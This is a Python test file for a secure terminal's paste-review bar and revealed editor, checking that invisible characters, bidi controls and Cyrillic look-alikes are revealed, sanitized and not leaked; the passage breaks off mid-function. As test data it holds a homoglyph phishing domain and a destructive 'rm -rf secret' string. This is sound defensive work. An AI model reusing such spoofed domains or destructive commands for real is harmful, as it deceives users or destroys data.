#!/usr/bin/python3 -Bsu
## Copyright (C) 2026 - 2026 ENCRYPTED SUPPORT LLC <adrelanos@whonix.org>
## See the file COPYING for copying conditions.

## AI-Assisted

## Tests for secure_terminal.review (the in-window review bar) and
## secure_terminal.revealed_editor (the editable, revealed box it hosts). Built and
## driven offscreen. Covers the EVIDENCE-FIRST model: the box opens FULLY REVEALED
## (invisibles/bidi shown as named badges, nothing pre-dropped); the CONTENT-DRIVEN
## Deliver -- red + disabled "<verb> blocked - N hidden" while any invisible/bidi/control
## remains, amber "<verb> unicode" when only look-alikes remain, no-colour "<verb> ASCII"
## when pure ASCII; the Text-transformations group (Keep printable / Strip / ASCII-fold,
## green/amber in the app's green=safe language) + Restore original (re-reveal) + Reject;
## the anti-fat-finger countdown gating Deliver for a paste; that a delivery re-sanitizes
## the box + un-reviewed tail (per the active tier) and dispatches to the tab; the copy +
## clipboard relabels; and the widget's atomic-token editing / caret / click-snap. PyQt6
## is REQUIRED: it fails loud (exit 1), never a silent skip, when unavailable.

import ast
import inspect
import sys
import time

from st_qt_platform import require_wayland
require_wayland('secure-terminal-tests(review)')

try:
    from PyQt6.QtWidgets import QApplication, QWidget
    from PyQt6.QtGui import (QKeyEvent, QMouseEvent, QTextCursor, QGuiApplication,
                             QWheelEvent, QResizeEvent)
    from PyQt6.QtCore import Qt, QEvent, QMimeData, QPointF, QPoint, QSize
    from secure_terminal.review import ReviewBar
    from secure_terminal.revealed_editor import RevealedEditor
    from secure_terminal.sanitize import sanitize_clipboard_unicode
except Exception as exc:  # fail closed: a required dependency must not silently skip
    sys.stderr.write('secure-terminal-tests: FAIL missing dependency: %s\n' % exc)
    sys.exit(1)

import secure_terminal.review as _rev                                          # noqa: E402

APP = QApplication.instance() or QApplication([])

_failures = 0


def ok(cond, msg):
    global _failures
    if cond:
        print('ok   %s' % msg)
    else:
        _failures += 1
        print('FAIL: %s' % msg)


def eq(got, want, msg):
    ok(got == want, '%s (got %r, want %r)' % (msg, got, want))


def key_ev(key, mods=Qt.KeyboardModifier.NoModifier, text=''):
    return QKeyEvent(QEvent.Type.KeyPress, key, mods, text)


CYR_A = chr(0x0430)      # CYRILLIC SMALL LETTER A -- a look-alike of 'a'
RTL = chr(0x202E)        # RIGHT-TO-LEFT OVERRIDE -- a bidi control (invisible)
ZWSP = chr(0x200B)       # ZERO WIDTH SPACE -- an invisible
E_ACUTE = chr(0x00E9)    # e-acute: honest foreign non-ASCII (nonascii class, no band)


class _FakeTerm:
    """Stand-in for the tab that held the text: the bar reads its theme, mode, font
    and zoom (the box follows them) and dispatches the choice back to it."""
    def __init__(self):
        self._theme = 'dark'
        self._mode = 'detail'
        self._markings = True
        self.dispatched = []
        self.last_text: str | None = None

    def current_font_family(self):
        return 'Hack'

    def current_mode(self):
        return self._mode

    def current_zoom(self):
        return 100

    def _bracketed_paste_active(self):
        return False

    def dispatch_pending_paste(self, action, text: 'str | None' = None):
        self.dispatched.append(('paste', action))
        self.last_text = text

    def dispatch_pending_copy(self, action, text: 'str | None' = None):
        self.dispatched.append(('copy', action))
        self.last_text = text


class _FakeClip:
    """The clipboard holder ReviewBar dispatches to -- NOT a terminal: it exposes
    only _theme (no current_mode / font / zoom), so the bar's follow-the-tab guards
    take their has-not branch."""
    def __init__(self):
        self._theme = 'light'
        self.dispatched = []
        self.last_text = None

    def dispatch_pending_clipboard(self, action, text=None):
        self.dispatched.append(('clipboard', action))
        self.last_text = text


_win = QWidget()
_bar = ReviewBar(_win)


# ======================================================================
# RevealedEditor -- the widget, in isolation
# ======================================================================
_ed = RevealedEditor()
# Shown + laid out WIDE so short hard-newline lines never soft-wrap: the caret
# navigation (Home/End/Up/Down) reads its target off the rendered layout, so a
# real viewport width is needed for visual rows to equal the logical lines these
# assertions expect (the soft-wrap case is exercised separately below).
_ed.show()
_ed.resize(800, 400)
APP.processEvents()

# set_source: keep printable look-alikes, drop invisibles, preserve newlines
_ed.set_source('ex' + CYR_A + 'mple' + ZWSP + '.com\nsecond')
eq(_ed.source(), 'ex' + CYR_A + 'mple.com\nsecond',
   'set_source drops the invisible, keeps the look-alike + newline')
eq(_ed._pos, len(_ed.source()), 'caret opens at the end of the box')
_doc = _ed.toPlainText()
ok('\n' in _doc, 'the box renders multi-line')
ok('CYRILLIC' in _doc, 'the look-alike is revealed as a detail badge')

# set_source_revealed: KEEP the deception characters (invisibles/bidi) as evidence, only
# normalize the chars the cell model cannot show 1:1 (CRLF->\n, drop lone CR/BS/BEL/ESC)
_ed.set_source_revealed('ex' + CYR_A + 'mple' + ZWSP + RTL + '.com\r\nsecond\rX\x07\x1b')
eq(_ed.source(), 'ex' + CYR_A + 'mple' + ZWSP + RTL + '.com\nsecondX',
   'set_source_revealed keeps invisible+bidi (evidence), collapses CRLF, drops lone CR/BEL/ESC')
_rdoc = _ed.toPlainText()
ok('ZERO WIDTH SPACE' in _rdoc and 'RIGHT-TO-LEFT OVERRIDE' in _rdoc,
   'the revealed box names the invisible + bidi as badges in place')

# atomic-token Backspace: one Del removes the whole source char + its badge
_ed.set_source('ex' + CYR_A + 'mple.com\nsecond')          # reset to a known keep-printable state
_idx = _ed.source().index(CYR_A) + 1
_ed._pos = _idx
_ed.keyPressEvent(key_ev(Qt.Key.Key_Backspace))
eq(_ed.source(), 'exmple.com\nsecond', 'one Backspace removes the whole look-alike source char')
ok('CYRILLIC' not in _ed.toPlainText(), 'the badge is gone after a single Backspace (atomic token)')
# Backspace at index 0 is a no-op
_ed._pos = 0
_ed.keyPressEvent(key_ev(Qt.Key.Key_Backspace))
eq(_ed.source(), 'exmple.com\nsecond', 'Backspace at the start is a no-op')
# Delete mid-buffer removes the char AFTER the caret; Delete at the end is a no-op
_ed.set_source('abc')
_ed._pos = 1
_ed.keyPressEvent(key_ev(Qt.Key.Key_Delete))
eq(_ed.source(), 'ac', 'Delete removes the char after the caret')
_ed._pos = len(_ed.source())
_ed.keyPressEvent(key_ev(Qt.Key.Key_Delete))
eq(_ed.source(), 'ac', 'Delete at the end is a no-op')

# typing inserts source cells; a typed invisible is dropped; Enter makes a newline
_ed.set_source('cat')
_ed._pos = 3
_ed.keyPressEvent(key_ev(Qt.Key.Key_Space, text=' '))
_ed.keyPressEvent(key_ev(Qt.Key.Key_X, text='x'))
eq(_ed.source(), 'cat x', 'typing inserts source characters')
_ed.keyPressEvent(key_ev(0, text=ZWSP))       # a typed invisible sanitizes to '' -> no-op insert
eq(_ed.source(), 'cat x', 'a typed invisible is dropped on insert (empty chunk)')
_ed.keyPressEvent(key_ev(Qt.Key.Key_Return))
_ed.keyPressEvent(key_ev(Qt.Key.Key_B, text='b'))
eq(_ed.source(), 'cat x\nb', 'Enter inserts a newline; the next char lands on line 2')

# IME / compose input goes through inputMethodEvent, NOT keyPressEvent. Without the override
# the base QPlainTextEdit would apply the commit AND preedit straight to the document,
# bypassing _text (the sole authority Deliver reads) -- so composed input could deliver text
# the review never saw. The commit must route through _text; a preedit must NOT be committed.
from PyQt6.QtGui import QInputMethodEvent as _QIME                # noqa: E402
_ed.set_source('cat')
_ed._pos = 3
_ime = _QIME()
_ime.setCommitString('X')
_ed.inputMethodEvent(_ime)
eq(_ed.source(), 'catX', 'an IME commit string is routed through _text, not the base document')
# ALSO assert the rendered document stays a pure render of _text: a handler that commits
# through _text but then also lets the base widget insert (super().inputMethodEvent) would
# leave source()=='catX' while the DOCUMENT shows 'catXX'. Pure ASCII renders 1:1.
eq(_ed.toPlainText(), 'catX', 'the document stays in sync with _text (base did not also insert)')
_pre = _QIME('compose', [])                    # composition in progress (preedit only)
_ed.inputMethodEvent(_pre)
eq(_ed.source(), 'catX', 'an IME preedit is NOT committed into _text (kept off the box)')
_imz = _QIME()
_imz.setCommitString(ZWSP)                      # a committed invisible is sanitized away
_ed.inputMethodEvent(_imz)
eq(_ed.source(), 'catX', 'an IME-committed invisible is dropped, like a typed one')

# navigation: Left/Right (with the no-op edges), Home/End
_ed.set_source('hello\nworld')
_ed._pos = 0
_ed.keyPressEvent(key_ev(Qt.Key.Key_Left))
eq(_ed._pos, 0, 'Left at the start is a no-op')
_ed._pos = len(_ed.source())
_ed.keyPressEvent(key_ev(Qt.Key.Key_Right))
eq(_ed._pos, len(_ed.source()), 'Right at the end is a no-op')
_ed._pos = 2
_ed.keyPressEvent(key_ev(Qt.Key.Key_Right))
eq(_ed._pos, 3, 'Right advances one source char')
_ed.keyPressEvent(key_ev(Qt.Key.Key_Left))
eq(_ed._pos, 2, 'Left retreats one source char')
_ed._pos = len(_ed.source())              # end of 'world'
_ed.keyPressEvent(key_ev(Qt.Key.Key_Home))
eq(_ed._pos, 6, 'Home moves to the start of the current line')
_ed.keyPressEvent(key_ev(Qt.Key.Key_End))
eq(_ed._pos, 11, 'End moves to the end of the current line')

# vertical motion, keeping the column, with clamps + edges
_ed.set_source('abcdef\ngh')
_ed._pos = 4                              # 'e' on line 1
_ed.keyPressEvent(key_ev(Qt.Key.Key_Down))
eq(_ed._pos, 9, 'Down clamps the column to the shorter target line (end of gh)')
_ed.keyPressEvent(key_ev(Qt.Key.Key_Down))
eq(_ed._pos, len(_ed.source()), 'Down on the last line goes to the very end')
_ed._pos = 8                              # 'h' on line 2 (col 1)
_ed.keyPressEvent(key_ev(Qt.Key.Key_Up))
eq(_ed._pos, 1, 'Up keeps the column onto the previous line')
_ed._pos = 2                              # line 1 -> Up with no previous line
_ed.keyPressEvent(key_ev(Qt.Key.Key_Up))
eq(_ed._pos, 0, 'Up on the first line goes to the very start')
# Down into a LONGER next line keeps the column exactly (no clamp)
_ed.set_source('ab\ncdef')
_ed._pos = 2                              # end of line 1 (col 2)
_ed.keyPressEvent(key_ev(Qt.Key.Key_Down))
eq(_ed._pos, 5, 'Down into a longer line keeps the column (index 5)')

# SOFT-WRAP visual-row navigation: in detail/reveal the box wraps to the width with NO
# document newline, so Up/Down and Home/End must follow the WRAPPED rows the user sees,
# not the logical '\n' line. A narrow box loaded with one long, newline-free line has many
# visual rows in one logical line. (Regression: the old caret math walked logical newlines,
# so Down from col 0 jumped to the logical end and Home/End acted on the whole line.)
_wrap = RevealedEditor()
_wrap.set_mode('detail')
_wrap.show()
_wrap.resize(200, 200)                    # narrow -> 'a'*200 wraps to many visual rows
APP.processEvents()
_wrap.set_source('a' * 200)               # one logical line (ASCII -> font-env-robust wrap)
APP.processEvents()
_wrap._pos = 0
_wrap.keyPressEvent(key_ev(Qt.Key.Key_Down))
ok(0 < _wrap._pos < 200,
   'Down from the first visual row lands on the next WRAPPED row, not the logical end')
_row2 = _wrap._pos
_wrap.keyPressEvent(key_ev(Qt.Key.Key_Up))
eq(_wrap._pos, 0, 'Up from the second visual row returns to the first (index 0)')
_wrap._pos = _row2 + 1                     # one column into the second visual row
_wrap.keyPressEvent(key_ev(Qt.Key.Key_Home))
eq(_wrap._pos, _row2,
   'Home moves to the exact start of the current WRAPPED row, not source index 0')
_wrap._pos = _row2
_wrap.keyPressEvent(key_ev(Qt.Key.Key_End))
ok(_row2 < _wrap._pos < 200,
   'End moves to the end of the current WRAPPED row, not the logical line end')

# SOFT-WRAP + wide badge: a revealed invisible renders as a multi-column badge that, at a
# narrow width, wraps across several visual rows. Vertical nav must SKIP the whole badge to
# the next source cell -- a single Up/Down step can land back INSIDE the badge (same source
# index), which would trap the caret on it forever. (Regression: the first _visual_nav did.)
_badge = RevealedEditor()
_badge.set_mode('detail')
_badge.show()
_badge.resize(80, 200)                     # narrow -> the <..> badge wraps to >1 visual row
APP.processEvents()
_badge.set_source_revealed('hello\n' + ZWSP + '\nworld line three')
APP.processEvents()
_bsrc = _badge.source()
_badge._pos = 0
_badge._render()
for _ in range(12):                        # walk Down; must reach end-of-text, never stall
    _badge.keyPressEvent(key_ev(Qt.Key.Key_Down))
    if _badge._pos == len(_bsrc):
        break
eq(_badge._pos, len(_bsrc),
   'Down escapes a wrapped multi-row badge and reaches end-of-text (no caret trap)')
_badge._pos = len(_bsrc)
_badge._render()
for _ in range(12):                        # walk Up back to the first row, past the badge
    _badge.keyPressEvent(key_ev(Qt.Key.Key_Up))
    if _badge._pos == 0:
        break
eq(_badge._pos, 0,
   'Up escapes the wrapped multi-row badge back to the first row (no caret trap)')

# A wrapped ATOMIC badge spans several visual rows at ONE source index. Down must land PAST it
# (a different cell on a lower row), not on its start (still the same visual row); Home on a row
# that BEGINS mid-badge must stay on that row (the first boundary after the badge), not jump back
# to the badge's start on the row above. (Regression: nearest-snap put the caret on the wrong row.)
_EMOJI = chr(0x1F600)                       # detail mode renders it as a wide ASCII badge
_bx = RevealedEditor()
_bx.set_mode('detail')
_bx.show()
_bx.resize(180, 300)
APP.processEvents()
_bx.set_source_revealed('a' + _EMOJI)      # 'a' + badge wraps onto a second row at 180px
APP.processEvents()
_bx._pos = 0
_bx._render()
_bx.keyPressEvent(key_ev(Qt.Key.Key_Down))
eq(_bx._pos, len(_bx.source()),
   'Down past a wrapped atomic badge lands after it, not on its same-row start index')
_bx.set_source_revealed('a' + _EMOJI + 'b')
APP.processEvents()
_bx._pos = len(_bx.source())               # after 'b', on the last visual row
_bx._render()
_bx.keyPressEvent(key_ev(Qt.Key.Key_Home))
eq(_bx._pos, 2,
   'Home on a row that begins mid-badge stays on that row (after the badge), not the row above')

# the read-only Ctrl chords (select-all, copy) fall through to the base without mutating
_CTRL = Qt.KeyboardModifier.ControlModifier
_ed.set_source('abc')
_ed._pos = 1
_ed.keyPressEvent(key_ev(Qt.Key.Key_C, mods=_CTRL, text='\x03'))
eq(_ed.source(), 'abc', 'Ctrl+C (copy) does not mutate the box')
_ed.keyPressEvent(key_ev(Qt.Key.Key_Insert, mods=_CTRL))
eq(_ed.source(), 'abc', 'Ctrl+Insert (copy) does not mutate the box')
# an UNLISTED Ctrl chord is swallowed entirely (no base edit action can reach the doc)
_ed.keyPressEvent(key_ev(Qt.Key.Key_Z, mods=_CTRL, text='\x1a'))
eq(_ed.source(), 'abc', 'an unlisted Ctrl chord (Ctrl+Z) is swallowed, no mutation')
# a key with no text and no handler falls through to the base
_ed.keyPressEvent(key_ev(Qt.Key.Key_F5))
eq(_ed.source(), 'abc', 'an unhandled no-text key falls through with no change')
# Esc is ignored so it can bubble to the review bar
_esc = key_ev(Qt.Key.Key_Escape)
_ed.keyPressEvent(_esc)
ok(not _esc.isAccepted(), 'the editor ignores Esc so it bubbles to the review bar')

# --- CRIT1 REGRESSION: source() must equal what the box VISIBLY shows, across every
# base-editor mutation vector. self._text is the ONLY authority (source()/Deliver read
# it); a base op that edits the rendered document without routing through _text desyncs
# it, so Deliver would cross STALE text. Each vector below FAILS on the pre-fix code
# (which passed Ctrl chords to super() and had no selection model): the base mutates the
# doc, source() stays the original.
ok(_ed.contextMenuPolicy() == Qt.ContextMenuPolicy.NoContextMenu,
   'the context menu is disabled (its Cut/Paste/Delete cannot edit the doc)')
ok(not _ed.acceptDrops(), 'drops are disabled (no drag-drop edit behind the model)')


def _select_src(ed, a, b):
    """Set the base cursor's selection over SOURCE range [a, b), via doc offsets --
    the same selection a mouse drag or Ctrl+A leaves for the edit ops to act on."""
    cur = ed.textCursor()
    cur.setPosition(ed._offset(a))
    cur.setPosition(ed._offset(b), QTextCursor.MoveMode.KeepAnchor)
    ed.setTextCursor(cur)


# Ctrl+A then Ctrl+X: the whole box is cut THROUGH THE MODEL, not just the visible doc
_ed.set_source('helloEVILworld')
_ed.keyPressEvent(key_ev(Qt.Key.Key_A, mods=_CTRL, text='\x01'))
_ed.keyPressEvent(key_ev(Qt.Key.Key_X, mods=_CTRL, text='\x18'))
eq(_ed.source(), '', 'Ctrl+A + Ctrl+X empties source() (no desync)')
# Ctrl+X on a mid selection removes exactly that source span
_ed.set_source('helloEVILworld')
_select_src(_ed, 5, 9)
_ed.keyPressEvent(key_ev(Qt.Key.Key_X, mods=_CTRL, text='\x18'))
eq(_ed.source(), 'helloworld', 'Ctrl+X removes exactly the selected span from source()')
# Ctrl+X does NOT write the (unreviewed) box text to the OS clipboard -- no exfil
_board = QGuiApplication.clipboard()
_board.setText('SENTINEL')
_ed.set_source('secretEVIL')
_select_src(_ed, 6, 10)
_ed.keyPressEvent(key_ev(Qt.Key.Key_X, mods=_CTRL, text='\x18'))
eq(_board.text(), 'SENTINEL', 'Ctrl+X writes nothing to the clipboard (no exfil of unreviewed text)')
# Ctrl+X with NO selection is a no-op (does not cut the line)
_ed.set_source('keep me')
_ed._pos = 3
_ed.keyPressEvent(key_ev(Qt.Key.Key_X, mods=_CTRL, text='\x18'))
eq(_ed.source(), 'keep me', 'Ctrl+X with no selection is a no-op')
# type-over-selection replaces the selection in source()
_ed.set_source('helloEVILworld')
_select_src(_ed, 5, 9)
_ed.keyPressEvent(key_ev(Qt.Key.Key_Z, text='Z'))
eq(_ed.source(), 'helloZworld', 'typing over a selection replaces it (no leftover hostile text)')
# typing a DROPPED invisible over a selection still deletes the selection
_ed.set_source('helloEVILworld')
_select_src(_ed, 5, 9)
_ed.keyPressEvent(key_ev(0, text=ZWSP))
eq(_ed.source(), 'helloworld', 'typing a dropped invisible over a selection deletes it')
# Ctrl+V paste over a selection replaces it, re-sanitized
_ed.set_source('helloEVILworld')
_select_src(_ed, 5, 9)
QGuiApplication.clipboard().setText('X' + ZWSP + 'Y')
_ed.keyPressEvent(key_ev(Qt.Key.Key_V, mods=_CTRL, text='\x16'))
eq(_ed.source(), 'helloXYworld', 'Ctrl+V replaces the selection with sanitized clipboard text')
# Backspace / Delete with a selection delete the whole selection (not one char)
_ed.set_source('helloEVILworld')
_select_src(_ed, 5, 9)
_ed.keyPressEvent(key_ev(Qt.Key.Key_Backspace))
eq(_ed.source(), 'helloworld', 'Backspace with a selection deletes the whole selection')
_ed.set_source('helloEVILworld')
_select_src(_ed, 5, 9)
_ed.keyPressEvent(key_ev(Qt.Key.Key_Delete))
eq(_ed.source(), 'helloworld', 'Delete with a selection deletes the whole selection')
# Ctrl+Backspace / Ctrl+Delete: word-delete through the model (no base word-delete)
_ed.set_source('rm -rf secret')
_ed._pos = len(_ed.source())
_ed.keyPressEvent(key_ev(Qt.Key.Key_Backspace, mods=_CTRL, text='\x08'))
eq(_ed.source(), 'rm -rf ', 'Ctrl+Backspace deletes the previous word through the model')
_ed.set_source('rm -rf secret')
_ed._pos = 0
_ed.keyPressEvent(key_ev(Qt.Key.Key_Delete, mods=_CTRL, text='\x7f'))
eq(_ed.source(), ' -rf secret', 'Ctrl+Delete deletes the next word through the model')
# word-delete from ON whitespace skips the run of spaces first (both directions)
_ed.set_source('ls  file')
_ed._pos = 2                                  # on the run of spaces
_ed.keyPressEvent(key_ev(Qt.Key.Key_Delete, mods=_CTRL, text='\x7f'))
eq(_ed.source(), 'ls', 'Ctrl+Delete from on spaces skips them, then deletes the next word')
_ed.set_source('file  ')
_ed._pos = 6                                  # after the trailing spaces
_ed.keyPressEvent(key_ev(Qt.Key.Key_Backspace, mods=_CTRL, text='\x08'))
eq(_ed.source(), '', 'Ctrl+Backspace from after trailing spaces skips them, then deletes the word')
# Ctrl+word-delete with a selection deletes the selection instead
_ed.set_source('helloEVILworld')
_select_src(_ed, 5, 9)
_ed.keyPressEvent(key_ev(Qt.Key.Key_Backspace, mods=_CTRL, text='\x08'))
eq(_ed.source(), 'helloworld', 'Ctrl+Backspace with a selection deletes the selection')
# a mouse press collapses any selection BEFORE the base sees it (no drag-move source)
_ed.set_source('abc')
_select_src(_ed, 0, 3)
ok(_ed.textCursor().hasSelection(), 'precondition: a selection is set')
_ed.mousePressEvent(QMouseEvent(QEvent.Type.MouseButtonPress, QPointF(0.0, 0.0),
                                Qt.MouseButton.LeftButton, Qt.MouseButton.LeftButton,
                                Qt.KeyboardModifier.NoModifier))
ok(not _ed.textCursor().hasSelection(),
   'a mouse press collapses the selection first (a drag-move cannot start)')

# --- COPY-OUT REGRESSION: copy (Ctrl+C / Ctrl+Insert / X11 PRIMARY all route through
# createMimeDataFromSelection) carries the REVIEWED SOURCE re-sanitized at the unicode
# tier -- look-alikes kept VISIBLE, invisibles/bidi/control DROPPED -- exactly what
# Deliver's Copy sends, NOT the rendered <U+XXXX>/box-stand-in badge text. FAILS on the
# pre-fix code: native copy lifted the DISPLAY glyphs, so a look-alike copied as a badge
# and the user's edits could not round-trip (the reported "my changes are missing").
def _mime_text(ed, a, b):
    _select_src(ed, a, b)
    return ed.createMimeDataFromSelection().text()


_ed.set_mode('detail')
_ed.set_source('ex' + CYR_A + 'mple')
eq(_mime_text(_ed, 0, len(_ed.source())), 'ex' + CYR_A + 'mple',
   'copy-out keeps the look-alike VISIBLE (not a <U+XXXX> badge)')
_ed.set_mode('box')                       # native copy used to lift the box stand-in glyph
eq(_mime_text(_ed, 0, len(_ed.source())), 'ex' + CYR_A + 'mple',
   'copy-out is mode-independent (box mode keeps the look-alike too, no stand-in)')
_ed.set_mode('detail')
_ed.set_source_revealed('a' + ZWSP + RTL + 'b')   # invisibles kept in _text as evidence
eq(_mime_text(_ed, 0, len(_ed.source())), 'ab',
   'copy-out drops invisibles/bidi (no exfil, no badge text) -- the unicode tier')
_ed.set_source('keep' + CYR_A + 'DROP')
eq(_mime_text(_ed, 4, 5), CYR_A, 'copy-out of a PARTIAL selection is exactly that source slice')
# round-trips through the box: paste-back of the copied text equals the unicode-tier source
_ed.set_source('ex' + CYR_A + 'mple')
_clip = _mime_text(_ed, 0, len(_ed.source()))
_ed_rt = RevealedEditor()
_ed_rt.set_source('')
_m_rt = QMimeData()
_m_rt.setText(_clip)
_ed_rt.insertFromMimeData(_m_rt)
eq(_ed_rt.source(), 'ex' + CYR_A + 'mple', 'copy-out round-trips (paste-back == source)')
# no selection -> the base path (empty mime), not a crash
_cur = _ed.textCursor()
_cur.clearSelection()
_ed.setTextCursor(_cur)
eq(_ed.createMimeDataFromSelection().text(), '',
   'copy-out with no selection yields empty mime (base path)')
# the real Ctrl+C key event lands the reviewed source (look-alike kept) on the clipboard
_cb = QGuiApplication.clipboard()
_cb.setText('SENTINEL')
_ed.set_source('ex' + CYR_A + 'mple')
_select_src(_ed, 0, len(_ed.source()))
_ed.keyPressEvent(key_ev(Qt.Key.Key_C, mods=_CTRL, text='\x03'))
eq(_cb.text(), 'ex' + CYR_A + 'mple',
   'Ctrl+C puts the reviewed source on the clipboard (look-alike kept), not a badge')
# a selection sitting INSIDE one wide badge must copy that badge's source char, NOT ""
# -- nearest-snap mapped both endpoints to the same index -> empty slice -> the copy
# CLOBBERED the clipboard with "". floor/ceil cover the touched cell instead.
_ed.set_mode('detail')
_ed.set_source_revealed('paypa' + CYR_A + '.com')   # CYR_A -> a wide <U+0430 ...> badge
_bstart = _ed._offset(5)                              # badge (source index 5) doc span
_cur = _ed.textCursor()
_cur.setPosition(_bstart + 2)                         # strictly inside the badge
_cur.setPosition(_bstart + 5, QTextCursor.MoveMode.KeepAnchor)
_ed.setTextCursor(_cur)
ok(_ed.textCursor().hasSelection(), 'precondition: a sub-badge selection is set')
eq(_ed.createMimeDataFromSelection().text(), CYR_A,
   'a selection inside one badge copies that badge source char, not "" (no clipboard clobber)')

# paste INTO the box is re-sanitized; a None mime source inserts nothing
_ed.set_source('a')
_ed._pos = 1
_m = QMimeData()
_m.setText('X' + ZWSP + CYR_A)            # invisible dropped, look-alike kept
_ed.insertFromMimeData(_m)
eq(_ed.source(), 'aX' + CYR_A, 'a paste into the box drops the invisible, keeps the look-alike')
_ed.insertFromMimeData(None)
eq(_ed.source(), 'aX' + CYR_A, 'a None mime source inserts nothing')

# appearance follow: theme (known + unknown), mode (known + unknown), font, zoom
_ed.apply_theme('light')
eq(_ed._theme, 'light', 'apply_theme sets a known theme')
_ed.apply_theme('bogus')
eq(_ed._theme, 'light', 'apply_theme falls back to light for an unknown theme')
_ed.set_mode('show')
eq(_ed._mode, 'show', 'set_mode sets a known mode')
_ed.set_mode('bogus')
eq(_ed._mode, 'detail', 'set_mode falls back to detail for an unknown mode')
_ed.set_font_family('')
eq(_ed._font_family, 'Hack', 'set_font_family falls back to the default for an empty name')
_ed.set_font_family('DejaVu Sans Mono')
eq(_ed._font_family, 'DejaVu Sans Mono', 'set_font_family follows the tab family')
_ed.apply_zoom(150)
eq(_ed._zoom, 150, 'apply_zoom follows the tab zoom')
_ed.apply_zoom('not-an-int')
eq(_ed._zoom, 150, 'apply_zoom ignores a non-integer value (keeps the current zoom)')

# _format tint: a look-alike wears a banded risk class (confusable, bg set); honest
# foreign wears a fg-only tint (nonascii, bg None); plain ASCII is uncoloured. Rendering
# a box with all three (detail mode) exercises every _format branch.
_ed.set_mode('detail')
_ed.apply_theme('dark')
_ed.set_source('a' + CYR_A + E_ACUTE)
ok('CYRILLIC' in _ed.toPlainText() and 'ACUTE' in _ed.toPlainText(),
   'the box detail-renders a look-alike and honest-foreign badge (exercises the tints)')

# click-snap: an offset inside a wide badge snaps to a source-cell boundary
_ed.set_source('a' + CYR_A + 'b')
_a1 = _ed._offset(1)
_a2 = _ed._offset(2)
ok((_a2 - _a1) > 1, 'the look-alike badge occupies multiple columns')
_snap = _ed._source_index_for_doc_pos(_a1 + 1)
ok(_snap in (1, 2), 'a click inside the badge snaps to a cell boundary (got %d)' % _snap)
eq(_ed._source_index_for_doc_pos(0), 0, 'a click at column 0 snaps to source index 0')
eq(_ed._source_index_for_doc_pos(_a2), 2, 'a click at a boundary snaps exactly to it')
# drive mousePressEvent itself (covers the snap + re-render wiring)
_mev = QMouseEvent(QEvent.Type.MouseButtonPress, QPointF(0.0, 0.0),
                   Qt.MouseButton.LeftButton, Qt.MouseButton.LeftButton,
                   Qt.KeyboardModifier.NoModifier)
_ed.mousePressEvent(_mev)
ok(0 <= _ed._pos <= len(_ed.source()), 'a mouse press places the caret at a valid source index')

# --- CRIT1 REGRESSION: the doc<->source mapping must be MONOTONIC + select exactly the
# VISIBLE characters, in ALL display modes. In 'show' a >8 combining-mark (Zalgo) run
# collapses to ONE box glyph; the old prefix-render _offset then went NON-monotonic
# across the cluster (a prefix cutting it showed the partial marks as separate cells),
# so the binary search returned mid-cluster indices and a selection after the cluster
# deleted the WRONG (invisible) bytes while the visible chars still delivered. FAILS on
# the pre-fix code in 'show'.
_ACUTE = chr(0x0301)                                   # combining acute
_DISPLAY_MODES = ('box', 'show', 'reveal', 'detail')


def _select_doc(ed, a, b):
    cur = ed.textCursor()
    cur.setPosition(ed._offset(a))
    cur.setPosition(ed._offset(b), QTextCursor.MoveMode.KeepAnchor)
    ed.setTextCursor(cur)


for _mode in _DISPLAY_MODES:
    _ze = RevealedEditor()
    _ze.set_mode(_mode)
    _ze.set_source('a' + _ACUTE * 9 + 'XYZ')           # 9 marks: >8, collapses in 'show'
    _src = _ze.source()
    # _offset monotonic non-decreasing across every source index
    _offs = [_ze._offset(_i) for _i in range(len(_src) + 1)]
    ok(all(_offs[_i] <= _offs[_i + 1] for _i in range(len(_src))),
       '%s: _offset is monotonic across a collapsed Zalgo cluster' % _mode)
    # selecting the VISIBLE trailing "XYZ" and deleting removes exactly XYZ
    _x = _src.index('X')
    _select_doc(_ze, _x, _x + 3)
    _ze.keyPressEvent(key_ev(Qt.Key.Key_Delete))
    eq(_ze.source(), 'a' + _ACUTE * 9,
       '%s: deleting the visibly-selected XYZ removes exactly XYZ (right bytes)' % _mode)

# a >_COMBINING_RUN_MAX Zalgo flood is capped in the box source, so the source stays 1:1
# with the render cells (no stored-but-undrawn marks that would desync the mapping)
_flood = RevealedEditor()
_flood.set_source('a' + _ACUTE * 100 + 'b')
_run = _maxrun = 0
for _ch in _flood.source():
    if _ch == _ACUTE:
        _run += 1
        _maxrun = max(_maxrun, _run)
    else:
        _run = 0
ok(_maxrun <= 32, 'a Zalgo flood is capped at 32 marks/run in the box source (got %d)' % _maxrun)
# an insert that JOINS two sub-cap runs into an over-cap flood is re-capped
_join = RevealedEditor()
_join.set_source('a' + _ACUTE * 20)
_join._pos = len(_join.source())
_join_mime = QMimeData()
_join_mime.setText(_ACUTE * 20)
_join.insertFromMimeData(_join_mime)                   # 20 + 20 across the splice -> >32
_run = _maxrun = 0
for _ch in _join.source():
    if _ch == _ACUTE:
        _run += 1
        _maxrun = max(_maxrun, _run)
    else:
        _run = 0
ok(_maxrun <= 32, 'an insert joining two sub-cap runs is re-capped to 32 (got %d)' % _maxrun)
# a multi-line box: the mapping round-trips across the newline (covers the \n branch)
_ml = RevealedEditor()
_ml.set_source('ab\ncd')
ok(all(_ml._offset(_i) <= _ml._offset(_i + 1) for _i in range(len(_ml.source()))),
   'the mapping is monotonic across a newline')
eq(_ml._source_index_for_doc_pos(_ml._offset(4)), 4,
   'a doc offset on line 2 maps back to the right source index across the newline')


# ======================================================================
# RENDER PARITY: the box renders IDENTICALLY to the console
# ======================================================================
# The box (RevealedEditor) and the terminal (SecureTerminal) share ONE render surface
# (_RenderedTextView): the same marking format, the whitespace-dot / tab-arrow paint
# overlays, the 2px bar caret, the palette theme, the ligature-off font and the per-mode
# wrap. These assertions lock that the box did not re-implement (and so cannot drift from)
# any of it. Each WS/TAB assertion FAILS on the pre-unification box (grey-fg _format, no
# overlay, no _WS_DOT_PROP/_TAB_MARK_PROP).
from secure_terminal.terminal import (                                          # noqa: E402
    _RenderedTextView, _WS_DOT_PROP as _WSP, _TAB_MARK_PROP as _TABP,
    _WS_DOT_GLYPH as _WSG, _TAB_MARK_GLYPH as _TABG)
from secure_terminal.sanitize import THEMES as _THEMES                          # noqa: E402
from PyQt6.QtGui import QColor as _QColor, QPalette as _QPalette                # noqa: E402


def _frag_props(ed, prop):
    """Count document fragments in the box carrying `prop` (the WS-dot / tab-arrow flag)."""
    n = 0
    block = ed.document().begin()
    while block.isValid():
        it = block.begin()
        while not it.atEnd():
            frag = it.fragment()
            if frag.isValid() and frag.charFormat().property(prop):
